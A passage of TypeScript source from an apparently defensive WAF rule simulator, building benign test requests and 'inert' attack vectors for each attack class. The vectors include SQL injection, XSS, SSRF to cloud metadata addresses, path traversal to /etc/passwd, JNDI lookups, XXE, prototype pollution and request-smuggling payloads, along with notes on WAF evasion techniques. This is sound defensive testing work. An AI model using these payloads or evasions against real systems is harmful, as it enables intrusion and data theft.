        hasHeader(req.headers, 'transfer-encoding') &&
        hasHeader(req.headers, 'content-length');
      if (hasCrlf || hasClTeConflict) {
        return {
          matched: true,
          reason: hasClTeConflict
            ? `Blocked conflicting Transfer-Encoding + Content-Length headers on ${provider}.`
            : `Blocked CRLF injection sequence in URI on ${provider}.`,
        };
      }
      return {
        matched: false,
        reason: `No CRLF or CL/TE smuggling marker matched on ${provider}.`,
      };
    }

    case 'cors_csrf_guard': {
      const expectedOrigin = context.hostname
        ? `https://${context.hostname.toLowerCase()}`
        : 'https://app.example.com';
      const isMutating = ['POST', 'PUT', 'PATCH', 'DELETE'].includes(req.method.toUpperCase());
      const origin = getHeaderLower(req.headers, 'origin').toLowerCase();
      if (isMutating && origin.length > 0 && origin !== expectedOrigin) {
        return {
          matched: true,
          reason: `Blocked mutating cross-origin request with untrusted Origin '${origin}' on ${provider}.`,
        };
      }
      return { matched: false, reason: `Request passed Origin/CSRF guard on ${provider}.` };
    }

    case 'cve_http_virtual_patch': {
      const knownCve = context.cve_id ? KNOWN_HTTP_CVES[context.cve_id] : undefined;
      const targetHeader = (context.header_name ?? knownCve?.header ?? null)?.toLowerCase() ?? null;
      if (targetHeader) {
        if (hasHeader(req.headers, targetHeader)) {
          return {
            matched: true,
            reason: `Blocked CVE exploit header '${targetHeader}' on ${provider}.`,
          };
        }
        return { matched: false, reason: `Header '${targetHeader}' absent on request.` };
      }
      if (context.content_type) {
        const ct = getHeaderLower(req.headers, 'content-type').toLowerCase();
        if (ct.includes(context.content_type.toLowerCase())) {
          return {
            matched: true,
            reason: `Matched CVE Content-Type guard '${context.content_type}' on ${provider}.`,
          };
        }
        return { matched: false, reason: `Content-Type did not match CVE guard.` };
      }
      const rawUri = `${req.path.toLowerCase()}${req.query ? `?${req.query.toLowerCase()}` : ''}`;
      const checksMiddlewareHeader = provider !== 'nginx' && provider !== 'aws_waf';
      if (
        /(?:%ad|\.\.\/|%2e%2e)/i.test(rawUri) ||
        (checksMiddlewareHeader && hasHeader(req.headers, 'x-middleware-subrequest'))
      ) {
        return {
          matched: true,
          reason: `Matched generic HTTP CVE virtual-patch marker on ${provider}.`,
        };
      }
      return { matched: false, reason: `No HTTP CVE virtual-patch marker matched on ${provider}.` };
    }
  }
}

function buildBenignSimulationCorpus(
  attackClass: WafAttackClass,
  context: WafExtractedContext
): readonly SimulatedHttpRequest[] {
  const host = context.hostname ?? 'api.example.com';
  const scopedPath =
    context.route_path ??
    (attackClass === 'graphql_abuse'
      ? '/graphql'
      : attackClass === 'credential_stuffing_rate_abuse'
        ? '/api/v1/auth/login'
        : attackClass === 'sensitive_endpoint_exposure'
          ? '/api/v1/status'
          : '/api/v1/orders');
  const method: WafHttpMethod = context.http_method ?? 'GET';
  const param = context.parameter_name ?? 'q';
  const trustedOrigin = `https://${host}`;
  const authHeaders: Record<string, string> = {
    authorization: 'Bearer panoptes-sim-session-placeholder',
    'user-agent': 'NorthwindClient/2.4',
  };

  // Universal 7 realistic benign samples across real production traffic.
  const baseSamples: SimulatedHttpRequest[] = [
    {
      id: 'benign-apostrophe-name',
      label: "Customer query with apostrophe name (O'Brien)",
      method,
      host,
      path: attackClass === 'sensitive_endpoint_exposure' ? '/api/v1/customers' : scopedPath,
      query: `${param}=O%27Brien&billing_name=D%27Angelo`,
      headers: { ...authHeaders, origin: trustedOrigin },
      body: '',
      simulatedBurstPerMin: 2,
    },
    {
      id: 'benign-valid-json',
      label: 'Valid JSON payload with customer notes',
      method: context.http_method ?? 'POST',
      host,
      path: attackClass === 'sensitive_endpoint_exposure' ? '/api/v1/orders' : scopedPath,
      query: '',
      headers: {
        ...authHeaders,
        'content-type': 'application/json',
        origin: trustedOrigin,
      },
      body: JSON.stringify({
        customer: "O'Brien",
        order_id: 'ord-2026-0042',
        notes: 'Standard quarterly invoice from Northwind Ledger',
        items: 3,
      }),
      simulatedBurstPerMin: 3,
    },
    {
      id: 'benign-valid-graphql',
      label: 'Legitimate GraphQL query for order listing',
      method: context.http_method ?? 'POST',
      host,
      path: attackClass === 'graphql_abuse' ? scopedPath : '/graphql',
      query: '',
      headers: {
        ...authHeaders,
        'content-type': 'application/json',
        origin: trustedOrigin,
      },
      body: JSON.stringify({
        query: 'query GetOrders($limit: Int!) { orders(limit: $limit) { id total status } }',
        variables: { limit: 25 },
      }),
      simulatedBurstPerMin: 4,
    },
    {
      id: 'benign-pagination',
      label: 'Standard pagination and sorting query parameters',
      method,
      host,
      path: attackClass === 'sensitive_endpoint_exposure' ? '/api/v1/orders' : scopedPath,
      query: 'page=2&limit=50&sort=created_at_desc&status=active',
      headers: { ...authHeaders, origin: trustedOrigin },
      body: '',
      simulatedBurstPerMin: 5,
    },
    {
      id: 'benign-healthz',
      label: 'Kubernetes / load balancer /healthz probe',
      method: 'GET',
      host,
      path: '/healthz',
      query: '',
      headers: { 'user-agent': 'kube-probe/1.31' },
      body: '',
      simulatedBurstPerMin: 6,
    },
    {
      id: 'benign-webhook-post',
      label: 'Legitimate partner webhook POST with signature header',
      method: 'POST',
      host,
      path: '/api/v1/webhooks/billing',
      query: '',
      headers: {
        ...authHeaders,
        'content-type': 'application/json',
        'x-webhook-signature': 'v1=synthetic-valid-hmac',
      },
      body: JSON.stringify({
        event: 'invoice.paid',
        tenant: 'northwind-ledger',
        amount_cents: 4200,
      }),
      simulatedBurstPerMin: 2,
    },
    {
      id: 'benign-utf8-search',
      label: 'Encoded UTF-8 internationalized search terms',
      method,
      host,
      path: attackClass === 'sensitive_endpoint_exposure' ? '/api/v1/search' : scopedPath,
      query: `${param}=caf%C3%A9+r%C3%A9sum%C3%A9+na%C3%AFve&locale=fr-FR`,
      headers: { ...authHeaders, origin: trustedOrigin },
      body: '',
      simulatedBurstPerMin: 2,
    },
  ];

  // Plus 2 class-specific realistic benign samples (>= 9 total per class).
  const extraSamples: SimulatedHttpRequest[] = [];
  switch (attackClass) {
    case 'sql_injection':
      extraSamples.push(
        {
          id: 'benign-sqli-order-filter',
          label: 'Legitimate multi-column order filter with hyphenated IDs',
          method,
          host,
          path: scopedPath,
          query: `${param}=created_at_desc&region=us-east-1&currency=USD`,
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-sqli-numeric-range',
          label: 'Legitimate date range and numeric threshold parameters',
          method,
          host,
          path: scopedPath,
          query: `${param}=amount_desc&min_total=100&max_total=5000`,
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'cross_site_scripting':
      extraSamples.push(
        {
          id: 'benign-xss-math-expr',
          label: 'Benign mathematical comparison in search query',
          method,
          host,
          path: scopedPath,
          query: `${param}=budget+2+%3C+5+and+10+%3E+3`,
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-xss-email-display',
          label: 'Benign support contact query parameter',
          method,
          host,
          path: scopedPath,
          query: `${param}=security-team%40example.com`,
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'ssrf':
      extraSamples.push(
        {
          id: 'benign-ssrf-public-webhook',
          label: 'Legitimate public HTTPS partner callback URL',
          method,
          host,
          path: scopedPath,
          query: `${param}=https%3A%2F%2Fhooks.example.com%2Fevents`,
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-ssrf-status-endpoint',
          label: 'Legitimate public documentation URL',
          method,
          host,
          path: scopedPath,
          query: `${param}=https%3A%2F%2Fdocs.example.com%2Fapi%2Fv1`,
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'path_traversal':
      extraSamples.push(
        {
          id: 'benign-path-nested-doc',
          label: 'Legitimate nested report filename',
          method,
          host,
          path: scopedPath,
          query: `${param}=reports%2F2026%2Fq2-summary.pdf`,
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-path-versioned-asset',
          label: 'Legitimate dotted semantic version in filename',
          method,
          host,
          path: scopedPath,
          query: `${param}=northwind-agent-v2.1.4.tar.gz`,
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'command_injection_rce':
      extraSamples.push(
        {
          id: 'benign-rce-export-csv',
          label: 'Legitimate CSV export with ISO date range',
          method,
          host,
          path: scopedPath,
          query: 'format=csv&from=2026-01-01&to=2026-06-30',
          headers: authHeaders,
          body: JSON.stringify({ format: 'csv', columns: ['id', 'status', 'created_at'] }),
        },
        {
          id: 'benign-rce-ci-agent',
          label: 'Legitimate automation user-agent without expression tokens',
          method,
          host,
          path: scopedPath,
          query: 'format=json',
          headers: { ...authHeaders, 'user-agent': 'PanoptesCI/1.0' },
          body: '',
        }
      );
      break;
    case 'xxe_xml_injection':
      extraSamples.push(
        {
          id: 'benign-xxe-clean-json',
          label: 'Legitimate JSON invoice payload',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: JSON.stringify({ invoice_id: 'inv-1024', currency: 'USD', total: 19900 }),
        },
        {
          id: 'benign-xxe-plain-text',
          label: 'Legitimate plain-text invoice status request',
          method: 'GET',
          host,
          path: scopedPath,
          query: 'invoice_id=inv-1024',
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'auth_bypass_missing_auth':
      extraSamples.push(
        {
          id: 'benign-auth-bearer-admin',
          label: 'Authenticated admin request with Bearer header and no rewrite headers',
          method,
          host,
          path: scopedPath,
          query: 'view=summary',
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-auth-session-cookie',
          label: 'Authenticated browser request with session cookie',
          method,
          host,
          path: scopedPath,
          query: '',
          headers: { cookie: 'panoptes_session=synthetic-session-id' },
          body: '',
        }
      );
      break;
    case 'credential_stuffing_rate_abuse':
      extraSamples.push(
        {
          id: 'benign-rate-normal-login',
          label: 'Normal user login request (2 req/min)',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { 'content-type': 'application/json', origin: trustedOrigin },
          body: JSON.stringify({ email: 'analyst@example.com' }),
          simulatedBurstPerMin: 2,
        },
        {
          id: 'benign-rate-small-office-nat',
          label: 'Small office NAT steady traffic (12 req/min)',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { 'content-type': 'application/json', origin: trustedOrigin },
          body: JSON.stringify({ email: 'operator@example.com' }),
          simulatedBurstPerMin: 12,
        }
      );
      break;
    case 'open_redirect':
      extraSamples.push(
        {
          id: 'benign-redir-relative-path',
          label: 'Safe relative redirect path inside same application',
          method,
          host,
          path: scopedPath,
          query: `${context.parameter_name ?? 'redirect'}=%2Fdashboard%2Forders%3Ftab%3Dopen`,
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-redir-no-param',
          label: 'Callback request without redirect parameter',
          method,
          host,
          path: scopedPath,
          query: 'code=synthetic-oauth-code&state=synthetic-state',
          headers: authHeaders,
          body: '',
        }
      );
      break;
    case 'graphql_abuse':
      extraSamples.push(
        {
          id: 'benign-gql-mutation',
          label: 'Legitimate small GraphQL mutation',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: JSON.stringify({
            query: 'mutation AckAlert($id: ID!) { acknowledgeAlert(id: $id) { id status } }',
            variables: { id: 'alrt-12' },
          }),
        },
        {
          id: 'benign-gql-persisted',
          label: 'Legitimate persisted query hash request',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: JSON.stringify({
            operationName: 'DashboardSummary',
            extensions: { persistedQuery: { version: 1, sha256Hash: 'abc123def456' } },
          }),
        }
      );
      break;
    case 'sensitive_endpoint_exposure':
      extraSamples.push(
        {
          id: 'benign-sens-env-status',
          label: 'Legitimate public API route /api/v1/environment-info',
          method: 'GET',
          host,
          path: '/api/v1/environment-info',
          query: '',
          headers: authHeaders,
          body: '',
        },
        {
          id: 'benign-sens-public-docs',
          label: 'Legitimate public documentation page /docs/getting-started',
          method: 'GET',
          host,
          path: '/docs/getting-started',
          query: '',
          headers: { 'user-agent': 'NorthwindBrowser/1.0' },
          body: '',
        }
      );
      break;
    case 'deserialization_prototype_pollution':
      extraSamples.push(
        {
          id: 'benign-deser-preferences',
          label: 'Legitimate JSON user preferences update',
          method: context.http_method ?? 'PATCH',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: JSON.stringify({ theme: 'dark', compact_tables: true, timezone: 'UTC' }),
        },
        {
          id: 'benign-deser-nested-settings',
          label: 'Legitimate nested notification settings object',
          method: context.http_method ?? 'PATCH',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: JSON.stringify({ notifications: { digest: 'daily', quiet_hours: false } }),
        }
      );
      break;
    case 'crlf_header_smuggling':
      extraSamples.push(
        {
          id: 'benign-crlf-clean-query',
          label: 'Legitimate request with Content-Length only (no Transfer-Encoding)',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: 'next=%2Forders',
          headers: { ...authHeaders, 'content-length': '24' },
          body: '{"status":"acknowledged"}',
        },
        {
          id: 'benign-crlf-chunked-only',
          label: 'Legitimate streaming request with Transfer-Encoding only (no Content-Length)',
          method: context.http_method ?? 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, 'transfer-encoding': 'chunked' },
          body: '{"batch":[]}',
        }
      );
      break;
    case 'cors_csrf_guard':
      extraSamples.push(
        {
          id: 'benign-cors-same-origin',
          label: 'Legitimate same-origin mutating request with trusted Origin header',
          method: 'POST',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, origin: trustedOrigin, 'content-type': 'application/json' },
          body: JSON.stringify({ email: 'ops@example.com' }),
        },
        {
          id: 'benign-cors-safe-get',
          label: 'Legitimate cross-origin read-only GET request',
          method: 'GET',
          host,
          path: scopedPath,
          query: '',
          headers: { ...authHeaders, origin: 'https://portal.example.com' },
          body: '',
        }
      );
      break;
    case 'cve_http_virtual_patch':
      extraSamples.push(
        {
          id: 'benign-cve-standard-api',
          label: 'Legitimate API request without CVE exploit headers or markers',
          method,
          host,
          path: scopedPath,
          query: 'view=dashboard',
          headers: { ...authHeaders, 'content-type': 'application/json' },
          body: '',
        },
        {
          id: 'benign-cve-internal-health',
          label: 'Legitimate status check on scoped route',
          method: 'GET',
          host,
          path: scopedPath,
          query: 'format=compact',
          headers: authHeaders,
          body: '',
        }
      );
      break;
  }

  return [...baseSamples, ...extraSamples];
}

/**
 * Curated strictly non-weaponized, inert defensive encoding test vectors for evaluating
 * temporary WAF coverage and identifying realistic bypass vectors.
 */
function buildInertAttackTestVectors(
  attackClass: WafAttackClass,
  context: WafExtractedContext
): readonly SimulatedHttpRequest[] {
  const host = context.hostname ?? 'api.example.com';
  const scopedPath =
    context.route_path ??
    (attackClass === 'graphql_abuse'
      ? '/graphql'
      : attackClass === 'credential_stuffing_rate_abuse'
        ? '/api/v1/auth/login'
        : attackClass === 'sensitive_endpoint_exposure'
          ? '/.env'
          : '/api/v1/orders');
  const dotPath = insertDotSegment(scopedPath);
  const method: WafHttpMethod =
    context.http_method ??
    (attackClass === 'cors_csrf_guard' ||
    attackClass === 'graphql_abuse' ||
    attackClass === 'xxe_xml_injection' ||
    attackClass === 'credential_stuffing_rate_abuse'
      ? 'POST'
      : 'GET');
  const altMethod: WafHttpMethod = method === 'GET' ? 'POST' : 'GET';
  const param = context.parameter_name ?? (attackClass === 'open_redirect' ? 'redirect' : 'q');
  const baseHeaders: Record<string, string> = {
    authorization: 'Bearer panoptes-sim-placeholder',
    'user-agent': 'PanoptesDefensiveSimulator/2.0',
  };

  interface ClassMarkerSet {
    readonly rawQuery: string;
    readonly urlEncodedQuery: string;
    readonly doubleEncodedQuery: string;
    readonly mixedCaseQuery: string;
    readonly jsonBody: string;
    readonly extraHeaders?: Readonly<Record<string, string>> | undefined;
    readonly rawPath?: string | undefined;
    readonly urlEncodedPath?: string | undefined;
    readonly doubleEncodedPath?: string | undefined;
    readonly mixedCasePath?: string | undefined;
    readonly dotNormPath?: string | undefined;
    readonly burstPerMin?: number | undefined;
    readonly classSpecific: {
      readonly id: string;
      readonly label: string;
      readonly technique: string;
      readonly method?: WafHttpMethod | undefined;
      readonly path?: string | undefined;
      readonly query: string;
      readonly headers?: Readonly<Record<string, string>> | undefined;
      readonly body: string;
      readonly burstPerMin?: number | undefined;
      readonly bypassRisk: {
        readonly id: string;
        readonly technique: string;
        readonly severity: Severity;
        readonly summary: string;
        readonly hardening_recommendation: string;
      };
    };
  }

  let markers: ClassMarkerSet;
  switch (attackClass) {
    case 'sql_injection':
      markers = {
        rawQuery: `${param}=1+or+1=1`,
        urlEncodedQuery: `${param}=1%20union%20select%201`,
        doubleEncodedQuery: `${param}=1%2520union%2520select%25201`,
        mixedCaseQuery: `${param}=1+UnIoN+SeLeCt+1`,
        jsonBody: JSON.stringify({ [param]: '1 union select 1' }),
        classSpecific: {
          id: 'vec-sqli-comment-split',
          label: 'Inline SQL comment obfuscation (UN/**/ION SE/**/LECT)',
          technique: 'sql_inline_comment_obfuscation',
          query: `${param}=1+un/**/ion+se/**/lect+1`,
          body: '',
          bypassRisk: {
            id: 'bypass-sqli-comment-split',
            technique: 'sql_inline_comment_obfuscation',
            severity: 'high',
            summary:
              'Inline SQL comments or dialect-specific syntax can split keyword tokens and evade regex WAF rules.',
            hardening_recommendation:
              'Replace raw SQL concatenation with parameterized queries or prepared statements; never rely on WAF keyword signatures for SQLi defense.',
          },
        },
      };
      break;

    case 'cross_site_scripting':
      markers = {
        rawQuery: `${param}=<script>/*inert*/</script>`,
        urlEncodedQuery: `${param}=%3Cscript%3E%2F*inert*%2F%3C%2Fscript%3E`,
        doubleEncodedQuery: `${param}=%253Cscript%253E`,
        mixedCaseQuery: `${param}=<ScRiPt>/*inert*/</ScRiPt>`,
        jsonBody: JSON.stringify({ [param]: '<svg onload=inert>' }),
        classSpecific: {
          id: 'vec-xss-dom-fragment',
          label: 'Client-side DOM hash fragment / HTML entity evasion',
          technique: 'dom_hash_or_html_entity_evasion',
          query: `${param}=&#x3c;img+src=x+onpointerenter=inert&#x3e;`,
          body: '',
          bypassRisk: {
            id: 'bypass-xss-dom-entity',
            technique: 'dom_hash_or_html_entity_evasion',
            severity: 'high',
            summary:
              'Uncommon event handlers, HTML entity encodings, and client-side URL hash fragments (#...) bypass edge XSS signatures.',
            hardening_recommendation:
              'Remove unsafe HTML sinks (dangerouslySetInnerHTML / innerHTML), apply contextual output encoding, and deploy a strict Content-Security-Policy.',
          },
        },
      };
      break;

    case 'ssrf':
      markers = {
        rawQuery: `${param}=http://169.254.169.254/latest/meta-data/`,
        urlEncodedQuery: `${param}=http%3A%2F%2F169.254.169.254%2Flatest`,
        doubleEncodedQuery: `${param}=http%253A%252F%252F169%252e254%252e169%252e254`,
        mixedCaseQuery: `${param}=http://MeTaDaTa.GoOgLe.InTeRnAl/`,
        jsonBody: JSON.stringify({ [param]: 'http://169.254.169.254/latest' }),
        classSpecific: {
          id: 'vec-ssrf-decimal-ip',
          label: 'Alternate decimal IP / DNS rebinding host (2852039166)',
          technique: 'alternate_ip_encoding_or_dns_rebinding',
          query: `${param}=http://2852039166/latest/meta-data/`,
          body: '',
          bypassRisk: {
            id: 'bypass-ssrf-decimal-dns',
            technique: 'alternate_ip_encoding_or_dns_rebinding',
            severity: 'critical',
            summary:
              'Decimal/hex IP notations, 302 redirects from public hosts, and DNS rebinding completely bypass string-based WAF SSRF rules.',
            hardening_recommendation:
              'Enforce outbound host allowlists, disable redirects or re-validate every hop, validate resolved DNS IPs before connect, and require IMDSv2.',
          },
        },
      };
      break;

    case 'path_traversal':
      markers = {
        rawQuery: `${param}=../../etc/passwd`,
        urlEncodedQuery: `${param}=%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
        doubleEncodedQuery: `${param}=%252e%252e%252f%252e%252e%252fetc%252fpasswd`,
        mixedCaseQuery: `${param}=%2E%2E%2Fetc%2Fpasswd`,
        jsonBody: JSON.stringify({ [param]: '../../etc/passwd' }),
        classSpecific: {
          id: 'vec-path-overlong-utf8',
          label: 'Overlong / double-encoded separator marker (%252e%252e%255c)',
          technique: 'double_encoded_backslash_traversal',
          query: `${param}=%252e%252e%255cwindows%255cwin.ini`,
          body: '',
          bypassRisk: {
            id: 'bypass-path-overlong',
            technique: 'double_encoded_backslash_traversal',
            severity: 'high',
            summary:
              'Double-encoded path separators or symlinks inside origin storage bypass single-pass edge traversal patterns.',
            hardening_recommendation:
              'Map files to opaque IDs or verify canonical path.resolve(baseDir, input) containment and reject symlinks at the origin.',
          },
        },
      };
      break;

    case 'command_injection_rce':
      markers = {
        rawQuery: `${param}=inert;id`,
        urlEncodedQuery: `${param}=%24%7Bjndi%3Aldap%3A%2F%2Fexample.invalid%2Finert%7D`,
        doubleEncodedQuery: `${param}=%2524%257Bjndi%253Aldap%253A%252F%252Fexample.invalid%257D`,
        mixedCaseQuery: `${param}=\${JnDi:LdAp://example.invalid/inert}`,
        jsonBody: JSON.stringify({ [param]: '${jndi:ldap://example.invalid/inert}' }),
        classSpecific: {
          id: 'vec-rce-nested-jndi',
          label: 'Nested expression lookup obfuscation (${${lower:j}ndi:...})',
          technique: 'nested_expression_obfuscation',
          query: `${param}=\${\${lower:j}ndi:ldap://example.invalid/inert}`,
          body: '',
          bypassRisk: {
            id: 'bypass-rce-nested-expr',
            technique: 'nested_expression_obfuscation',
            severity: 'critical',
            summary:
              'Nested lookup syntax or base64-wrapped shell arguments evade static regex RCE rules at the edge.',
            hardening_recommendation:
              'Remove shell execution (use execFile with shell: false), eliminate dynamic expression evaluation on untrusted data, and upgrade vulnerable frameworks.',
          },
        },
      };
      break;

    case 'xxe_xml_injection':
      markers = {
        rawQuery: 'xml=<!DOCTYPE+inert>',
        urlEncodedQuery: 'xml=%3C%21ENTITY+inert+SYSTEM%3E',
        doubleEncodedQuery: 'xml=%253C%2521ENTITY%2520inert%253E',
        mixedCaseQuery: 'xml=<!DoCtYpE+inert>',
        jsonBody: '<?xml version="1.0"?><!DOCTYPE inert [<!ENTITY x SYSTEM "file:///inert">]><r/>',
        extraHeaders: { 'content-type': 'application/xml' },
        classSpecific: {
          id: 'vec-xxe-utf16-body',
          label: 'UTF-16 / compressed XML body evading ASCII byte regex',
          technique: 'charset_or_compression_body_evasion',
          method: 'POST',
          query: '',
          headers: { 'content-type': 'text/plain; charset=utf-16', 'content-encoding': 'gzip' },
          body: '003c00210045004e0054004900540059',
          bypassRisk: {
            id: 'bypass-xxe-charset-gzip',
            technique: 'charset_or_compression_body_evasion',
            severity: 'high',
            summary:
              'UTF-16/UTF-32 XML encodings or compressed/oversized bodies evade ASCII edge body regex matching.',
            hardening_recommendation:
              'Disable DOCTYPE and external entity resolution directly in every XML parser (disallow-doctype-decl / defusedxml).',
          },
        },
      };
      break;

    case 'auth_bypass_missing_auth': {
      const spoofHeader = context.header_name ?? 'x-original-url';
      markers = {
        rawQuery: '',
        urlEncodedQuery: '',
        doubleEncodedQuery: 'bypass=%252e%252e%252fadmin',
        mixedCaseQuery: '',
        jsonBody: JSON.stringify({ note: 'unauthenticated-body-probe' }),
        extraHeaders: { [spoofHeader]: '/admin/internal' },
        classSpecific: {
          id: 'vec-auth-idor-valid-token',
          label: 'Valid low-privilege token accessing another tenant object (BOLA/IDOR)',
          technique: 'application_level_bola_idor',
          query: 'tenant_id=other-tenant-999',
          headers: { authorization: 'Bearer low-priv-valid-token-placeholder' },
          body: '',
          bypassRisk: {
            id: 'bypass-auth-bola-idor',
            technique: 'application_level_bola_idor',
            severity: 'critical',
            summary:
              'A WAF cannot inspect session claims, tenant ownership, or fine-grained RBAC rules for authenticated requests.',
            hardening_recommendation:
              'Enforce central authentication and object-level tenant authorization middleware in application code and add dual-principal authorization tests.',
          },
        },
      };
      break;
    }

    case 'credential_stuffing_rate_abuse':
      markers = {
        rawQuery: 'attempt=burst-raw',
        urlEncodedQuery: 'attempt=burst%20encoded',
        doubleEncodedQuery: 'attempt=burst%2520double',
        mixedCaseQuery: 'Attempt=BurstMixed',
        jsonBody: JSON.stringify({ email: 'user@example.com', attempt: 'burst-json' }),
        burstPerMin: 60,
        classSpecific: {
          id: 'vec-rate-distributed-low-slow',
          label: 'Distributed low-and-slow spray across rotating IPs (5 req/min per IP)',
          technique: 'distributed_ip_low_and_slow_spray',
          method: 'POST',
          query: '',
          body: JSON.stringify({ email: 'user@example.com' }),
          burstPerMin: 5,
          bypassRisk: {
            id: 'bypass-rate-distributed-ips',
            technique: 'distributed_ip_low_and_slow_spray',
            severity: 'high',
            summary:
              'Distributed residential-proxy bursts stay beneath per-IP edge rate limits (5 req/min per IP).',
            hardening_recommendation:
              'Implement per-account lockout/backoff, passkeys/MFA, and credential-stuffing telemetry inside the application auth layer.',
          },
        },
      };
      break;

    case 'open_redirect':
      markers = {
        rawQuery: `${param}=https://evil.example/landing`,
        urlEncodedQuery: `${param}=https%3A%2F%2Fevil.example%2Flanding`,
        doubleEncodedQuery: `${param}=https%253A%252F%252Fevil.example%252Flanding`,
        mixedCaseQuery: `${param}=HtTpS://evil.example/landing`,
        jsonBody: JSON.stringify({ [param]: 'https://evil.example/landing' }),
        classSpecific: {
          id: 'vec-redir-backslash-authority',
          label: 'Browser-normalized backslash / @-authority redirect (/@evil.example)',
          technique: 'backslash_or_userinfo_redirect_evasion',
          query: `${param}=/%5cevil.example`,
          body: '',
          bypassRisk: {
            id: 'bypass-redir-backslash',
            technique: 'backslash_or_userinfo_redirect_evasion',
            severity: 'medium',
            summary:
              'Backslash (/\\evil.example) or userinfo (https://trusted.example@evil.example) tricks can bypass naive external-scheme regexes.',
            hardening_recommendation:
              'Allowlist explicit relative paths (starting with single / and never // or /\\) or validate parsed URL.origin against a static allowlist in code.',
          },
        },
      };
      break;

    case 'graphql_abuse':
      markers = {
        rawQuery: 'query={__schema{types{name}}}',
        urlEncodedQuery: 'query=%7B__schema%7Btypes%7Bname%7D%7D%7D',
        doubleEncodedQuery: 'query=%257B__schema%257Btypes%257D%257D',
        mixedCaseQuery: 'query=query+InTrOsPeCtIoNqUeRy+%7B+__ScHeMa+%7B+name+%7D+%7D',
        jsonBody: JSON.stringify({
          query: 'query IntrospectionQuery { __schema { types { name } } }',
        }),
        classSpecific: {
          id: 'vec-gql-alias-amplification',
          label: 'Deeply nested alias amplification without __schema keyword',
          technique: 'graphql_ast_depth_and_alias_amplification',
          method: 'POST',
          query: '',
          body: JSON.stringify({
            query: '{ a1:orders{items{id}} a2:orders{items{id}} a3:orders{items{id}} }',
          }),
          bypassRisk: {
            id: 'bypass-gql-ast-depth',
            technique: 'graphql_ast_depth_and_alias_amplification',
            severity: 'high',
            summary:
              'WAF string filters cannot compute GraphQL AST query depth, alias fan-out, or resolver complexity.',
            hardening_recommendation:
              'Disable introspection in production and enforce query-depth, alias-count, and cost limits (or persisted queries) inside the GraphQL server.',
          },
        },
      };
      break;

    case 'sensitive_endpoint_exposure':
      markers = {
        rawQuery: '',
        urlEncodedQuery: '',
        doubleEncodedQuery: '',
        mixedCaseQuery: '',
        jsonBody: '',
        rawPath: scopedPath,
        urlEncodedPath: scopedPath.replaceAll('.', '%2e'),
        doubleEncodedPath: scopedPath.replaceAll('.', '%252e'),
        mixedCasePath: scopedPath.toUpperCase(),
        dotNormPath: dotPath,
        classSpecific: {
          id: 'vec-sens-direct-origin',
          label: 'Alternate virtual host or direct-to-origin bypass probe',
          technique: 'alternate_vhost_or_direct_origin_bypass',
          path: `${scopedPath}`,
          query: '',
          headers: { host: 'origin-internal.example.com' },
          body: '',
          bypassRisk: {
            id: 'bypass-sens-direct-origin',
            technique: 'alternate_vhost_or_direct_origin_bypass',
            severity: 'critical',
            summary:
              'Edge blocks leave sensitive files or debug endpoints exposed via direct origin IPs, alternate hostnames, or internal mesh traffic.',
            hardening_recommendation:
              'Remove secret/backup files from web roots and bind /metrics, /actuator, and /debug exclusively to loopback/private listeners.',
          },
        },
      };
      break;

    case 'deserialization_prototype_pollution':
      markers = {
        rawQuery: '__proto__[inert]=1',
        urlEncodedQuery: '%5f%5fproto%5f%5f%5binert%5d=1',
        doubleEncodedQuery: '%255f%255fproto%255f%255f=1',
        mixedCaseQuery: '__PrOtO__[inert]=1',
        jsonBody: '{"__proto__":{"inert":true}}',
        classSpecific: {
          id: 'vec-deser-unicode-escape',
          label: 'JSON Unicode-escaped key (\\u005f\\u005fproto\\u005f\\u005f)',
          technique: 'json_unicode_key_escape_evasion',
          method: 'POST',
          query: '',
          headers: { 'content-type': 'application/json' },
          body: '{"\\u005f\\u005fproto\\u005f\\u005f":{"inert":true}}',
          bypassRisk: {
            id: 'bypass-deser-unicode-escape',
            technique: 'json_unicode_key_escape_evasion',
            severity: 'high',
            summary:
              'JSON Unicode escape sequences (\\u005f\\u005fproto\\u005f\\u005f) decode to __proto__ inside JSON.parse while evading edge substring rules.',
            hardening_recommendation:
              'Validate parsed objects with strict Zod schemas, use Object.create(null) maps, and explicitly reject __proto__/constructor/prototype keys.',
          },
        },
      };
      break;

    case 'crlf_header_smuggling':
      markers = {
        rawQuery: 'next=%0d%0aX-Inert-Test:1',
        urlEncodedQuery: 'next=%0aX-Inert-Test%3A1',
        doubleEncodedQuery: 'next=%250d%250aX-Inert-Test:1',
        mixedCaseQuery: 'next=%0D%0AX-Inert-Test:1',
        jsonBody: JSON.stringify({ next: 'inert\r\nX-Inert-Test: 1' }),
        extraHeaders: { 'transfer-encoding': 'chunked', 'content-length': '20' },
        classSpecific: {
          id: 'vec-crlf-h2-downgrade',
          label: 'Conflicting Transfer-Encoding + Content-Length framing probe',
          technique: 'cl_te_request_smuggling_framing',
          method: 'POST',
          query: '',
          headers: { 'transfer-encoding': 'chunked', 'content-length': '16' },
          body: '0\r\n\r\n',
          bypassRisk: {
